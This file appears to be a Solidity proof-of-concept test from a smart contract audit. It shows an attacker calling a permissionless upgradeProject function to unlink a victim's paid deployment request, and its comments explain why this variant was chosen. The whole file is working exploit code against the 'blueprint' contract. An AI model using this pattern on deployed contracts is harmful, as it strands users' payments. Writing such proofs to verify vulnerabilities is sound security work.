// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L12_r2 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant WORKER = address(0xCAFE);
    uint256 internal constant COST = 100e18;

    bytes32 internal constant PID = keccak256("project-id");
    string internal constant BASE64_PROPOSAL = "proposal";
    string internal constant SERVER_1 = "https://one.example";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupPayment();

        bytes32 requestId = _createFirstRequest();
        _submitProof(requestId);

        // The project currently exposes the paid deployment request.
        (, , bytes32[] memory before) = blueprint.getProjectInfo(PID);
        assertEq(before.length, 1, "request not registered");

        // The claim's precondition (a second createAgent on the same projectId)
        // is unreachable: setProjectId reverts with "projectId already exists".
        // Closest realistic variant: anyone can reset the project's deployment
        // linkage via the permissionless upgradeProject, orphaning the paid request.
        vm.prank(ATTACKER);
        bool ok = _bypass(
            "attackerUpgradesVictimProject",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", PID)
        );
        assertTrue(ok, "bypass failed");

        (, , bytes32[] memory afterUpgrade) = blueprint.getProjectInfo(PID);
        assertEq(afterUpgrade.length, 0, "deployment request still linked");
    }

    function _setupPayment() private {
        mockToken.mint(USER, COST * 2);

        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createFirstRequest() private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createAgentWithToken(PID, BASE64_PROPOSAL, WORKER, SERVER_1, address(mockToken));
    }

    function _submitProof(bytes32 requestId) private {
        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(PID, requestId, "proof");
    }
}

